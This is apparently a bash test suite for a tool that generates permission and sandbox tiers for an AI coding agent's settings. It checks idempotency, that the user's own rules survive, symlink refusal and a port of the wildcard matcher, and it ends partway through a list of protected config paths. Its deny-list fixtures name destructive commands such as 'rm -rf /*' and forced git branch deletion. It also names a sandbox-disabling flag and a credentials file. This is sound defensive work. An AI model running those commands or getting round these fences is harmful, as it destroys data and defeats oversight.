#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"

source "$SCRIPT_DIR/helpers.sh"

# The tier generator is exercised in an isolated copy of .claude/, never against the
# repo's own settings.json. Lists merge across settings sources and never override
# (deny -> ask -> allow, no un-deny), so a tier can only be *lowered* by replacing the
# whole generated block: the properties below are what make that safe.
echo "[test_firewall] Tier generator: security.json, idempotency, round-trip, never-allowed set"
echo ""

SECURITY="$REPO_ROOT/.claude/security.json"
FIREWALL="$REPO_ROOT/.claude/bin/firewall.sh"
TIERS="off relaxed medium high"

assert_file_exists "$SECURITY" ".claude/security.json exists"
assert_file_exists "$FIREWALL" ".claude/bin/firewall.sh exists"
if [ ! -f "$SECURITY" ] || [ ! -f "$FIREWALL" ]; then
  echo "  (the remaining checks need both files; nothing to exercise yet)"
  print_summary
fi

WORK="$(new_tmp)" || exit 1
# An unguarded empty temp path truncated a tracked file once; never write without this.
if [ -z "${WORK:-}" ] || [ ! -d "$WORK" ]; then
  echo "  FAIL: could not create a temp dir (mktemp -d returned '${WORK:-}')"
  exit 1
fi
trap 'rm -rf "$WORK"' EXIT

# ── security.json shape ──────────────────────────────────────────────────────
echo "[security.json]"
assert_json_valid "$SECURITY" "security.json is valid JSON"
DECLARED_TIER="$(python3 -c "
import json
print(json.load(open('$SECURITY')).get('tier', '__MISSING__'))" 2>/dev/null || echo __ERROR__)"
TOTAL=$((TOTAL + 1))
case " $TIERS " in
  *" $DECLARED_TIER "*)
    echo "  PASS: security.json tier is one of off|relaxed|medium|high (got '$DECLARED_TIER')"
    PASS=$((PASS + 1)) ;;
  *)
    echo "  FAIL: security.json tier must be off|relaxed|medium|high (got '$DECLARED_TIER')"
    FAIL=$((FAIL + 1)) ;;
esac

# enforced.ruleIds records exactly what was written, so /firewall and update.sh can tell
# a kit rule from a user rule. A stale id means the record and the policy have drifted.
MISSING_IDS="$(python3 -c "
import json
sec = json.load(open('$SECURITY'))
live = json.load(open('$REPO_ROOT/.claude/settings.json'))
pool = set()
perms = live.get('permissions') or {}
for key in ('allow', 'ask', 'deny'):
    pool |= set(perms.get(key) or [])
sb = live.get('sandbox') or {}
pool |= set(sb.get('excludedCommands') or [])
for key, val in (sb.get('filesystem') or {}).items():
    if isinstance(val, list):
        pool |= set(val)
for key, val in (sb.get('network') or {}).items():
    if isinstance(val, list):
        pool |= set(val)
ids = (sec.get('enforced') or {}).get('ruleIds') or []
print(' '.join(r for r in ids if r not in pool) or 'none')" 2>/dev/null || echo __ERROR__)"
assert_eq "none" "$MISSING_IDS" "every enforced.ruleIds entry is present in the live settings.json lists"

# ── fixture: an isolated project whose .claude/ the generator may rewrite ────
mkdir -p "$WORK/proj/.claude/bin"
cp "$REPO_ROOT/.claude/settings.json" "$WORK/proj/.claude/settings.json"
cp "$SECURITY" "$WORK/proj/.claude/security.json"
cp "$FIREWALL" "$WORK/proj/.claude/bin/firewall.sh"
chmod +x "$WORK/proj/.claude/bin/firewall.sh"
(cd "$WORK/proj" && git init -q)

# Contract: `firewall.sh apply [<tier>]` regenerates the block in .claude/settings.json.
# `set` is accepted as a spelling of the same verb so a naming coin-flip is not a red test.
FW_VERB=""
fw_probe() {
  local v
  for v in apply set; do
    if (cd "$WORK/proj" && CLAUDE_PROJECT_DIR="$WORK/proj" \
        bash .claude/bin/firewall.sh "$v" relaxed) >"$WORK/probe.log" 2>&1; then
      FW_VERB="$v"; return 0
    fi
  done
  return 1
}
# fw <tier> [extra args...] -> RC, FW_OUT
fw() {
  local tier="$1"; shift
  set +e
  FW_OUT="$( (cd "$WORK/proj" && CLAUDE_PROJECT_DIR="$WORK/proj" \
    bash .claude/bin/firewall.sh "$FW_VERB" "$tier" "$@") 2>&1 )"
  RC=$?
  set -e
}

echo "[generator contract]"
TOTAL=$((TOTAL + 1))
if fw_probe; then
  echo "  PASS: firewall.sh '$FW_VERB <tier>' regenerates the block (exit 0)"
  PASS=$((PASS + 1))
else
  echo "  FAIL: firewall.sh rejected both 'apply <tier>' and 'set <tier>'"
  sed 's/^/    /' "$WORK/probe.log" | head -12
  FAIL=$((FAIL + 1))
  print_summary
fi

# ── idempotency: two applies of the same tier are byte-identical ─────────────
echo "[idempotency]"
fw relaxed
cp "$WORK/proj/.claude/settings.json" "$WORK/once.json"
fw relaxed
cp "$WORK/proj/.claude/settings.json" "$WORK/twice.json"
assert_cmd_success "cmp -s '$WORK/once.json' '$WORK/twice.json'" \
  "applying the same tier twice is byte-identical (no rule accretion)"

# ── round-trip: relaxed -> high -> relaxed restores the original bytes ───────
# Lists merge monotonically, so an implementation that appends instead of replacing
# would leave High's rules behind and pin the project at High forever.
echo "[round-trip]"
fw high
cp "$WORK/proj/.claude/settings.json" "$WORK/high.json"
fw relaxed
assert_cmd_success "cmp -s '$WORK/once.json' '$WORK/proj/.claude/settings.json'" \
  "relaxed -> high -> relaxed restores the relaxed bytes exactly"
TOTAL=$((TOTAL + 1))
if cmp -s "$WORK/once.json" "$WORK/high.json"; then
  echo "  FAIL: high and relaxed generate identical settings (the tier knob does nothing)"
  FAIL=$((FAIL + 1))
else
  echo "  PASS: high differs from relaxed (the tier knob changes policy)"
  PASS=$((PASS + 1))
fi

# ── descent from High leaves nothing behind, at the tier below it too ───────
# The MCP deny set now differs between Medium and High, so High is the first tier whose
# rules must be subtracted on the way down to Medium and not only to Relaxed. An apply
# that appended would leave mcp__cloudflare__execute in a Medium project forever.
echo "[descent from high]"
fw medium
cp "$WORK/proj/.claude/settings.json" "$WORK/medium-first.json"
fw high
fw medium
assert_cmd_success "cmp -s '$WORK/medium-first.json' '$WORK/proj/.claude/settings.json'" \
  "high -> medium restores the medium bytes exactly (no High-only rule left behind)"
fw relaxed

# ── the user's own rules survive every apply, the first included (#165) ──────
# ruleIds used to be built from the final lists, so a first apply recorded the rules it
# found as the kit's and the second deleted them: allow=2 ruleIds=0 -> 2/2 -> 0/0.
echo "[the user's own rules (#165)]"
OWN="$WORK/own"
mkdir -p "$OWN/.claude/bin"
cp "$FIREWALL" "$OWN/.claude/bin/firewall.sh"
own_fw() {
  set +e
  FW_OUT="$( (cd "$OWN" && CLAUDE_PROJECT_DIR="$OWN" bash .claude/bin/firewall.sh apply "$@") 2>&1 )"
  RC=$?
  set -e
}
# own_state <rule>... -> "<in lists> <in ruleIds> <scope>" counts over the given rules
own_state() {
  python3 - "$OWN" "$@" <<'PY' 2>/dev/null || echo __ERROR__
import json, sys
root, rules = sys.argv[1], sys.argv[2:]
s = json.load(open(root + "/.claude/settings.json"))
e = json.load(open(root + "/.claude/security.json")).get("enforced") or {}
live = []
def walk(o):
    if isinstance(o, dict):
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        live.extend(x for x in o if isinstance(x, str))
walk(s)
ids = e.get("ruleIds") or []
print(sum(live.count(r) for r in rules), sum(r in ids for r in rules), e.get("ruleIdsScope") or "unscoped")
PY
}
U1="Bash(mytool *)"; U2="Bash(./scripts/dev.sh *)"
printf '{\n  "permissions": {\n    "allow": ["%s", "%s"]\n  }\n}\n' "$U1" "$U2" > "$OWN/.claude/settings.json"
printf '{\n  "tier": "relaxed"\n}\n' > "$OWN/.claude/security.json"
assert_eq "2 0 unscoped" "$(own_state "$U1" "$U2")" "start: two user allow rules, no record"
own_fw
assert_eq "2 0 generated" "$(own_state "$U1" "$U2")" "first apply keeps both user rules and does not record them as the kit's"
own_fw
assert_eq "2 0 generated" "$(own_state "$U1" "$U2")" "second apply still has both (they used to be deleted here)"
own_fw high
own_fw relaxed
assert_eq "2 0 generated" "$(own_state "$U1" "$U2")" "relaxed -> high -> relaxed keeps both"
# Control for the refused dry run below: one a real apply would carry out exits 0.
own_fw high --dry-run
assert_eq "0" "$RC" "--dry-run of an apply that would succeed exits 0"

# A record a pre-fix first apply wrote: the user's rules sit in ruleIds beside the kit's,
# with no ruleIdsScope. A recorded string no tier, no retired rule set and no machine
# path could have produced is the user's and is kept; the kit's own stale entries still
# go: a retired allow, and an absolute .git path recorded on some other machine.
python3 - "$OWN/.claude/security.json" "$OWN/.claude/settings.json" "$U1" "$U2" <<'PY'
import json, sys
sec_p, set_p, u1, u2 = sys.argv[1:5]
sec, s = json.load(open(sec_p)), json.load(open(set_p))
e = sec["enforced"]
e.pop("ruleIdsScope")
machine = ["/elsewhere/repo/.git", "/elsewhere/bare.git", "/elsewhere/super/.git/modules/libs/proj"]
deny = ["Edit(//elsewhere/repo/.git/config)", "Edit(//elsewhere/super/.git/modules/libs/proj/hooks/**)"]
mine = "/home/me/other/.git/objects"
e["ruleIds"] += [u1, u2, "Bash(xargs *)", mine] + machine + deny
s["permissions"]["allow"].append("Bash(xargs *)")
s["permissions"]["deny"] += deny
s["sandbox"]["filesystem"]["allowWrite"] += machine + [mine]
json.dump(sec, open(sec_p, "w")); json.dump(s, open(set_p, "w"))
PY
assert_eq "2 2 unscoped" "$(own_state "$U1" "$U2")" "planted: a pre-fix record holding the user's rules"
own_fw
assert_eq "2 0 generated" "$(own_state "$U1" "$U2")" "a pre-fix record: the user's rules are kept and leave the record"
assert_contains "$FW_OUT" "are yours, were kept" "a pre-fix record: the apply says it kept them"
assert_contains "$FW_OUT" ".claude/settings.local.json, which the generator never touches" \
  "a pre-fix record: the kept note points at settings.local.json for rules that must outlive a tier change"
assert_eq "0 0 generated" "$(own_state "Bash(xargs *)" "/elsewhere/repo/.git" "/elsewhere/bare.git" \
  "/elsewhere/super/.git/modules/libs/proj" "Edit(//elsewhere/repo/.git/config)" \
  "Edit(//elsewhere/super/.git/modules/libs/proj/hooks/**)")" \
  "a pre-fix record: a retired kit rule and another machine's .git entries (worktree, bare, submodule) are still removed"
# Only the three shapes a git common dir resolves to are the kit's. A path inside some
# other repository's .git that the user granted is not one, and is kept like their allows.
assert_eq "1 0 generated" "$(own_state "/home/me/other/.git/objects")" \
  "a pre-fix record: a user's allowWrite inside another repository's .git is kept and leaves the record"

# A user rule byte-identical to a kit rule cannot be told apart from it. On a first apply
# it is the kit's (the kit wrote these lists before any record existed). After that, the
# first writer owns it: a rule the user had before a tier emitted it stays theirs, is
# not duplicated, and survives the tier that stops emitting it.
X_HIGH="$(python3 -c "
import json, sys
h = json.load(open(sys.argv[1]))['permissions']['deny']; r = set(json.load(open(sys.argv[2]))['permissions']['deny'])
print(next(x for x in h if x not in r))" "$WORK/high.json" "$WORK/once.json" 2>/dev/null || echo __ERROR__)"
python3 - "$OWN/.claude/settings.json" "$X_HIGH" <<'PY'
import json, sys
s = json.load(open(sys.argv[1])); s["permissions"]["deny"].insert(0, sys.argv[2])
json.dump(s, open(sys.argv[1], "w"))
PY
own_fw high
assert_eq "1 0 generated" "$(own_state "$X_HIGH")" "a user rule High also emits: one copy at High, still not recorded"
own_fw relaxed
assert_eq "1 0 generated" "$(own_state "$X_HIGH")" "...and it survives the descent to Relaxed, which does not emit it"
X_RELAXED="Bash(cargo build*)"
printf '{\n  "permissions": {\n    "allow": ["%s", "%s"]\n  }\n}\n' "$X_RELAXED" "$U1" > "$OWN/.claude/settings.json"
printf '{\n  "tier": "relaxed"\n}\n' > "$OWN/.claude/security.json"
own_fw
assert_eq "1 1 generated" "$(own_state "$X_RELAXED")" "first apply: a user rule identical to a kit rule is taken as the kit's (documented)"
assert_eq "1 0 generated" "$(own_state "$U1")" "first apply: the user rule beside it is not"

# Rule set 10 dropped 13 strings that every release before #165 emitted. An install
# upgrading from one still holds an unmarked record, so its re-apply must read each of
# them as the kit's and remove it. kit_owned() finds them only in LEGACY_RULE_IDS: no
# tier emits them now, and missing there, all 13 stayed, announced as the user's own.
DROPPED_10=("Bash(git -C *)" "Bash(claude *)" "Bash(claude)" "Bash(rm -rf /*)" "Bash(rm -rf ~*)"
            "Bash(rm -rf ~/*)" "Bash(rm -rf .*)" "Bash(git branch -D*)" "Bash(git branch *-D*)"
            "Bash(git branch --delete*)" "Bash(git branch *--delete*)" "Bash(git branch -f*)"
            "Bash(git branch * -f*)")
python3 - "$OWN/.claude/security.json" "$OWN/.claude/settings.json" "${DROPPED_10[@]}" <<'PY'
import json, sys
sec_p, set_p = sys.argv[1:3]
drop = sys.argv[3:]
sec, s = json.load(open(sec_p)), json.load(open(set_p))
e = sec["enforced"]
e.pop("ruleIdsScope", None)
e["ruleIds"] += drop
s.setdefault("permissions", {}).setdefault("deny", []).extend(drop)
json.dump(sec, open(sec_p, "w")); json.dump(s, open(set_p, "w"))
PY
assert_eq "13 13 unscoped" "$(own_state "${DROPPED_10[@]}")" "planted: a pre-#165 record holding the 13 rules rule set 10 dropped"
own_fw
assert_eq "0 0 generated" "$(own_state "${DROPPED_10[@]}")" "a pre-#165 record: every rule rule set 10 dropped is removed, none kept as the user's"
# The same for rule set 16: the five file-tool rules, and cargo's whole folder in allowWrite.
# Every release so far wrote both and an unmarked record. Kept as the user's, the old rules
# go on drawing a warning at every session start, and cargo goes on failing on Linux.
DROPPED_16=("Read(*)" "Edit(*)" "Write(*)" "Glob(*)" "Grep(*)" "~/.cargo")
python3 - "$OWN/.claude/security.json" "$OWN/.claude/settings.json" "${DROPPED_16[@]}" <<'PY'
import json, sys
sec_p, set_p = sys.argv[1:3]
drop = sys.argv[3:]
sec, s = json.load(open(sec_p)), json.load(open(set_p))
e = sec["enforced"]
e.pop("ruleIdsScope", None)
e["ruleIds"] += drop
s["permissions"]["allow"] += [r for r in drop if r.endswith("(*)")]
s["sandbox"]["filesystem"]["allowWrite"] += [r for r in drop if r.startswith("~/")]
json.dump(sec, open(sec_p, "w")); json.dump(s, open(set_p, "w"))
PY
assert_eq "6 6 unscoped" "$(own_state "${DROPPED_16[@]}")" "planted: a pre-#165 record holding the 6 entries rule set 16 dropped"
own_fw
assert_eq "0 0 generated" "$(own_state "${DROPPED_16[@]}")" "a pre-#165 record: every entry rule set 16 dropped is removed, none kept as the user's"

# ── harvest every tier once, then assert over the four generated files ──────
for t in $TIERS; do
  fw "$t"
  TOTAL=$((TOTAL + 1))
  if [ "$RC" -eq 0 ]; then
    echo "  PASS: firewall.sh accepts tier '$t'"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: firewall.sh rejected tier '$t' (exit $RC): $(printf '%s' "$FW_OUT" | head -3)"
    FAIL=$((FAIL + 1))
  fi
  cp "$WORK/proj/.claude/settings.json" "$WORK/gen.$t.json"
done
# Leave the fixture on the default so later checks read a representative file.
fw relaxed

# tier_prop <python expr over `d`> -> value, for one generated tier file
tier_prop() {
  python3 -c "
import json, sys
d = json.load(open(sys.argv[1]))
try:
    v = eval(sys.argv[2])
except (KeyError, IndexError, TypeError):
    v = '__MISSING__'
print(json.dumps(v) if isinstance(v, (list, dict)) else (str(v).lower() if isinstance(v, bool) else v))
" "$WORK/gen.$1.json" "$2" 2>/dev/null
}

# ── blockReadsOutsideWorkingDirectories: High only, and ABSENT elsewhere ────
# `false` is not equivalent to absent: the two scalars take the highest-precedence
# source, and a project `false` would override a user who set it true for themselves.
echo "[read fence]"
# read_fence <tier> -> "<holder>=<value>" for every object that carries the key, or 'none'.
# Checked wherever it is written rather than at one pinned path: what matters is that High
# sets it true exactly once and no other tier mentions it at all.
read_fence() {
  python3 -c "
import json, sys
d = json.load(open(sys.argv[1]))
KEY = 'blockReadsOutsideWorkingDirectories'
found = []
for name, holder in (('top', d), ('permissions', d.get('permissions')), ('sandbox', d.get('sandbox')),
                     ('sandbox.filesystem', (d.get('sandbox') or {}).get('filesystem'))):
    if isinstance(holder, dict) and KEY in holder:
        found.append('%s=%s' % (name, json.dumps(holder[KEY])))
print(' '.join(found) or 'none')" "$WORK/gen.$1.json" 2>/dev/null
}
assert_eq "permissions=true" "$(read_fence high)" \
  "High sets blockReadsOutsideWorkingDirectories: true, once, under permissions"
for t in off relaxed medium; do
  assert_eq "none" "$(read_fence "$t")" \
    "$t omits blockReadsOutsideWorkingDirectories entirely (absent, not false)"
done

# ── the sandbox switch: on from Medium, off at Off, and Relaxed's own (rule set 17) ──
# Relaxed leaves sandbox.enabled out. Not `false`, for the reason the read fence above is
# absent rather than false: a project value outranks the user's, so a `false` here would
# turn off a sandbox the user turned on in ~/.claude/settings.json. Relaxed's lists stay,
# because they are what a user who turns the sandbox on gets.
echo "[the sandbox switch by tier]"
sandbox_switch() {
  python3 -c "
import json, sys
sb = json.load(open(sys.argv[1])).get('sandbox') or {}
print(json.dumps(sb['enabled']) if 'enabled' in sb else 'absent')" "$WORK/gen.$1.json" 2>/dev/null
}
assert_eq "false" "$(sandbox_switch off)" "off writes sandbox.enabled: false"
assert_eq "absent" "$(sandbox_switch relaxed)" "relaxed leaves sandbox.enabled out (absent, not false)"
assert_eq "true" "$(sandbox_switch medium)" "medium turns the sandbox on"
assert_eq "true" "$(sandbox_switch high)" "high turns the sandbox on"
assert_eq "true" "$(tier_prop relaxed "d['sandbox']['network']['allowLocalBinding']")" \
  "relaxed keeps allowLocalBinding for a user who turns the sandbox on"
assert_eq "ok" "$(python3 -c "
import json, sys
r = json.load(open(sys.argv[1]))['sandbox']
m = json.load(open(sys.argv[2]))['sandbox']
need = (('excludedCommands',), ('network', 'deniedDomains'), ('filesystem', 'denyRead'),
        ('filesystem', 'denyWrite'), ('filesystem', 'allowWrite'))
def get(d, path):
    for k in path:
        d = (d or {}).get(k)
    return d or []
print(' '.join('.'.join(p) for p in need if not get(r, p)) or 'ok')" "$WORK/gen.relaxed.json" "$WORK/gen.medium.json" 2>/dev/null)" \
  "relaxed keeps its sandbox lists: excludedCommands, deniedDomains, denyRead, denyWrite, allowWrite"
# The record a Relaxed install got from rule set 16 or earlier carries enabled: true; the
# re-apply /update runs takes it out, and a user's own switch in settings.local.json is
# never the generator's to touch.
python3 -c 'import json, sys
d = json.load(open(sys.argv[1])); d["sandbox"]["enabled"] = True
json.dump(d, open(sys.argv[1], "w"), indent=2)' "$WORK/proj/.claude/settings.json"
printf '{"sandbox": {"enabled": true}}\n' > "$WORK/proj/.claude/settings.local.json"
fw relaxed
assert_eq "absent" "$(python3 -c "
import json
sb = json.load(open('$WORK/proj/.claude/settings.json')).get('sandbox') or {}
print(json.dumps(sb['enabled']) if 'enabled' in sb else 'absent')" 2>/dev/null)" \
  "a relaxed apply over a settings.json that turns the sandbox on takes the switch out"
assert_eq '{"sandbox": {"enabled": true}}' "$(cat "$WORK/proj/.claude/settings.local.json")" \
  "the user's own sandbox switch in settings.local.json is left as it was"
rm -f "$WORK/proj/.claude/settings.local.json"
fw relaxed

# ── a symlinked settings.json is refused, never written through ─────────────
echo "[symlinked settings.json]"
mkdir -p "$WORK/link/.claude/bin"
cp "$FIREWALL" "$WORK/link/.claude/bin/firewall.sh"
chmod +x "$WORK/link/.claude/bin/firewall.sh"
cp "$SECURITY" "$WORK/link/.claude/security.json"
printf '{"permissions": {"allow": ["Bash(echo canary)"]}}\n' > "$WORK/link/real-settings.json"
ln -s "$WORK/link/real-settings.json" "$WORK/link/.claude/settings.json"
cp "$WORK/link/real-settings.json" "$WORK/link/before.json"
set +e
LINK_OUT="$( (cd "$WORK/link" && CLAUDE_PROJECT_DIR="$WORK/link" \
  bash .claude/bin/firewall.sh "$FW_VERB" high) 2>&1 )"
LINK_RC=$?
set -e
assert_cmd_success "cmp -s '$WORK/link/before.json' '$WORK/link/real-settings.json'" \
  "a symlinked settings.json is left byte-identical (not written through)"
TOTAL=$((TOTAL + 1))
if [ "$LINK_RC" -ne 0 ] || grep -qiE 'symlink|symbolic|skip' <<<"$LINK_OUT"; then
  echo "  PASS: firewall.sh refuses a symlinked settings.json and says so"
  PASS=$((PASS + 1))
else
  echo "  FAIL: firewall.sh silently accepted a symlinked settings.json (exit 0, no notice)"
  FAIL=$((FAIL + 1))
fi

# ── no pattern in both deny and ask, at any tier ────────────────────────────
# Live defect this replaces: Bash(git clean -fd *) and Bash(git push --force *) were in
# both lists. Deny wins, so both asks were dead and High's move of recoverable git to
# ask would have been silently shadowed.
echo "[deny/ask overlap]"
for t in $TIERS; do
  OVERLAP="$(python3 -c "
import json
p = json.load(open('$WORK/gen.$t.json')).get('permissions') or {}
print(' '.join(sorted(set(p.get('ask') or []) & set(p.get('deny') or []))) or 'none')" 2>/dev/null)"
  assert_eq "none" "$OVERLAP" "$t: no pattern sits in both permissions.deny and permissions.ask"
done

# ── every wildcard holds with its gap empty, by Claude Code's matcher ───────
# A `*` with a space on both sides cannot be empty once spaces collapse: Bash(anchor *
# --final*) did not stop `anchor --final`, and Bash(git push * -f *) did not stop
# `git push origin -f`. A trailing ` *` that is the rule's ONLY wildcard is the exception
# — optional, so Bash(git prune *) does deny a bare `git prune`. fnmatch models neither
# fact, so this is a port of the matcher (code.claude.com/docs/en/permissions), pinned to
# the documented examples, and every rule is probed with every mix of empty and filled
# gaps. validate.sh carries the same port for its own run; the examples keep both honest.
echo "[empty gaps]"
cat > "$WORK/gap_probe.py" <<'PY'
import itertools, json, re, sys

def ws(s):
    return re.sub(r"[ \t]+", " ", s)

def ustars(pat):
    # indices of a * with an even run of preceding backslashes -- a real wildcard.
    # `\*` is a literal star (Claude Code's ESCAPED_STAR), not a gap.
    out = []
    for i, ch in enumerate(pat):
        if ch == "*":
            b, j = 0, i - 1
            while j >= 0 and pat[j] == "\\":
                b += 1; j -= 1
            if b % 2 == 0:
                out.append(i)
    return out

def unescape(s):
    return s.replace("\\*", "*").replace("\\\\", "\\")

def matches(rule, cmd):
    m = re.fullmatch(r"(.+):\*", rule)
    if m:
        return ws(cmd) == ws(m.group(1)) or ws(cmd).startswith(ws(m.group(1)) + " ")
    if not ustars(rule):
        return rule == cmd            # exact: `\*` stays literal, matches verbatim
    pat = ws(rule.strip())
    g, i = [], 0
    while i < len(pat):
        if pat[i] == "\\" and i + 1 < len(pat) and pat[i + 1] in ("*", "\\"):
            g.append("\x00ES\x00" if pat[i + 1] == "*" else "\x00EB\x00"); i += 2
        else:
            g.append(pat[i]); i += 1
    rx = re.sub(r"""[.+?^${}()|\[\]\\'"]""", lambda s: "\\" + s.group(0), "".join(g)).replace("*", ".*")
    rx = rx.replace("\x00ES\x00", r"\*").replace("\x00EB\x00", r"\\")
    if rx.endswith(" .*") and len(ustars(rule)) == 1:
        rx = rx[:-3] + "( .*)?"
    return re.fullmatch(rx, ws(cmd), re.S) is not None

def probes(pat):
    stars = ustars(pat)
    mand = {i for i in stars if re.search(r"(?:^|\s)-C\s*$|(?:^|\s)-$", pat[:i])}
    for empty in itertools.product((False, True), repeat=len(stars)):
        combo = dict(zip(stars, empty))
        if not any(empty) or any(combo[i] for i in mand):
            continue
        out, last = "", 0
        for i in stars:
            out += pat[last:i] + ("" if combo[i] else "ZZZ")
            last = i + 1
        cmd = re.sub(r" +", " ", unescape(out + pat[last:])).strip()
        if cmd:
            yield cmd

if sys.argv[1] == "--match":
    print("yes" if matches(sys.argv[2], sys.argv[3]) else "no")
    sys.exit(0)
if sys.argv[1] in ("--deny-matches", "--allow-matches"):
    key = sys.argv[1][2:-8]
    rules = (json.load(open(sys.argv[2])).get("permissions") or {}).get(key) or []
    hit = [r for r in rules if r.startswith("Bash(") and r.endswith(")") and matches(r[5:-1], sys.argv[3])]
    print(" ".join(hit) or "none")
    sys.exit(0)
if sys.argv[1] == "--documented":
    DOCUMENTED = [("ls *", "ls", True), ("ls *", "lsof", False), ("ls*", "lsof", True),
                  ("npm run *", "npm run", True), ("git log * main", "git log main", False),
                  ("git * main", "git log", False), ("* --version", "node --version", True),
                  ("* --help *", "npm --help x", True), ("* --help *", "npm --help", False),
                  ("ls:*", "ls", True), ("npm run build", "npm run build --watch", False)]
    bad = ["Bash(%s) on %r" % (r, c) for r, c, want in DOCUMENTED if matches(r, c) != want]
    print("; ".join(bad) or "none")
    sys.exit(0)

perms = json.load(open(sys.argv[1])).get("permissions") or {}
bad = []
for key in ("deny", "ask"):
    pats = [r[5:-1] for r in perms.get(key) or []
            if isinstance(r, str) and r.startswith("Bash(") and r.endswith(")")]
    for pat in pats:
        if "**" in pat:
            bad.append("%s:Bash(%s) is unmodelled" % (key, pat))
            continue
        for cmd in probes(pat):
            if not any(matches(o, cmd) for o in pats):
                bad.append("%s:Bash(%s) misses %r" % (key, pat, cmd))
print("; ".join(sorted(set(bad))[:6]) or "none")
PY
assert_eq "none" "$(python3 "$WORK/gap_probe.py" --documented 2>&1)" \
  "the matcher port agrees with every documented example (ls *, git log * main, * --help *, ...)"
for t in $TIERS; do
  assert_eq "none" "$(python3 "$WORK/gap_probe.py" "$WORK/gen.$t.json" 2>&1)" \
    "$t: every Bash deny wildcard holds with its gap empty (or another rule covers it)"
done
# Planted holes, one per shape; the check this replaced could see only the first. The
# rule set above is clean, so a probe that only ever said "none" would pass it too —
# these have to fail.
plant() { # plant <label> <expected substring> <add-rule|-> <drop-rule|->
  python3 - "$WORK/gen.medium.json" "$WORK/planted.json" "$3" "$4" <<'PY'
import json, sys
src, dst, add, drop = sys.argv[1:5]
s = json.load(open(src))
deny = [r for r in s["permissions"]["deny"] if r != drop]
if add != "-":
    deny.append(add)
s["permissions"]["deny"] = deny
json.dump(s, open(dst, "w"))
PY
  assert_contains "$(python3 "$WORK/gap_probe.py" "$WORK/planted.json" 2>&1)" "$2" "planted: $1"
}
plant "a mid gap, the twin dropped (Bash(anchor * --final*))" "misses 'anchor --final'" \
  - "Bash(anchor --final*)"
plant "a trailing gap in a two-wildcard rule, mid twin present" "misses 'git push ZZZ --force'" \
  "Bash(git push * --force *)" -
plant "a spaced mid * in a one-wildcard rule" "misses 'git log main'" "Bash(git log * main)" -
plant "a leading spaced *" "misses '--nuke'" "Bash(* --nuke)" -
# ...and the fact that lets a one-wildcard Bash(X *) stand without a Bash(X) twin: the
# rule itself decides the bare command. Read with fnmatch, all four of these look open.
for verb in "git prune" "git clean" "git restore" "git reflog expire"; do
  assert_eq "yes" "$(python3 "$WORK/gap_probe.py" --match "$verb *" "$verb" 2>&1)" \
    "Bash($verb *) denies a bare \`$verb\` by itself"
done

# ── Relaxed emits no permissions.ask at all ─────────────────────────────────
# `ask` hard-fails headless, and the kit's own GitHub Action runs inside this repo:
# Relaxed has to stay CI-safe. Prompts that Relaxed does want come from hooks.
echo "[relaxed is CI-safe]"
assert_eq "0" "$(python3 -c "
import json
p = json.load(open('$WORK/gen.relaxed.json')).get('permissions') or {}
print(len(p.get('ask') or []))" 2>/dev/null)" "relaxed emits zero permissions.ask entries"
assert_eq "0" "$(python3 -c "
import json
p = json.load(open('$WORK/gen.off.json')).get('permissions') or {}
print(len(p.get('ask') or []))" 2>/dev/null)" "off emits zero permissions.ask entries"
assert_eq "0" "$(python3 -c "
import json
p = json.load(open('$WORK/gen.medium.json')).get('permissions') or {}
print(len(p.get('ask') or []))" 2>/dev/null)" "medium emits zero permissions.ask entries"

# ── High asks before a workflow and before an unsandboxed retry, and nothing else ──
# Claude Code enforces an explicit ask rule in every permission mode, bypassPermissions
# included. High is interactive-only, so an ask there pauses where below High it would fail.
echo "[high's ask rules]"
assert_eq "Bash(dangerouslyDisableSandbox:true)|Workflow" "$(python3 -c "
import json
p = json.load(open('$WORK/gen.high.json')).get('permissions') or {}
print('|'.join(sorted(p.get('ask') or [])))" 2>/dev/null)" \
  "high emits exactly two permissions.ask entries: Workflow and Bash(dangerouslyDisableSandbox:true)"

# ── what each tier lets the agent write under .claude/ and ~/.claude/ ───────
# Asserted as an effective permission on a PATH, not as the presence of a rule string,
# because the regression this replaces was invisible: Edit(~/.claude/**) silently denied
# ~/.claude/projects/**/memory/**, the harness's own file-based agent memory, and
# ~/.claude/CLAUDE.md, which CLAUDE-solana.md tells every user project to write to. No
# allow rule can undo that — deny beats allow in every scope, with no un-deny primitive
# and no specificity tiebreak ("An allow rule can't carve an exception out of a deny
# rule", code.claude.com/docs/en/permissions) — so only the deny set decides, and only
# the deny set is consulted below.
echo "[writable config surface]"
# edit_denied <tier> <path> -> yes|no. `path` is either project-relative (".claude/x")
# or home-anchored ("~/.claude/x").
edit_denied() {
  python3 -c "
import json, re, sys

def to_regex(pat):
    'the glob dialect the kit emits: ** spans segments, * stays inside one'
    out, i = [], 0
    while i < len(pat):
        c = pat[i]
        if pat.startswith('/**', i):
            out.append('(?:/.*)?'); i += 3
        elif pat.startswith('**', i):
            out.append('.*'); i += 2
        elif c == '*':
            out.append('[^/]*'); i += 1
        elif c == '?':
            out.append('[^/]'); i += 1
        else:
            out.append(re.escape(c)); i += 1
    return re.compile('^' + ''.join(out) + r'\$')

path = sys.argv[2]
deny = (json.load(open(sys.argv[1])).get('permissions') or {}).get('deny') or []
for rule in deny:
    if not (rule.startswith('Edit(') and rule.endswith(')')):
        continue
    inner = rule[5:-1]
    if inner.startswith('~/'):
        if not path.startswith('~/'):
            continue
        cand, pat = path[2:], inner[2:]
    elif inner.startswith('//'):
        continue                      # absolute (managed settings); not these paths
    elif inner.startswith('/'):
        if path.startswith('~/'):
            continue
        cand, pat = path, inner[1:]   # /-anchored means project-root-relative
    else:
        continue
    if to_regex(pat).match(cand):
        print('yes'); break
else:
    print('no')" "$WORK/gen.$1.json" "$2" 2>/dev/null
}

# CONFIG is High-only: below it, the kit defers to a user who chose to customize their
# own installation. "Customizing your installation" describes settings.json exactly —
# declarative config, tuned by hand.
SELF_PROTECTED_CONFIG=".claude/settings.json
.claude/settings.local.json
.claude/security.json
.mcp.json
~/.claude/settings.json
~/.claude/.credentials.json
~/.claude/agents/x.md
~/.claude/commands/x.md
~/.claude/skills/x/SKILL.md
~/.claude/rules/x.md
~/.claude/output-styles/x.md
~/.claude/plugins/config.json
~/.claude/cowork_plugins/config.json
~/.claude/workflows/x.js
~/.claude/routines/x.json
~/.claude/shell-snapshots/snapshot-zsh-1.sh
~/.claude/local/claude
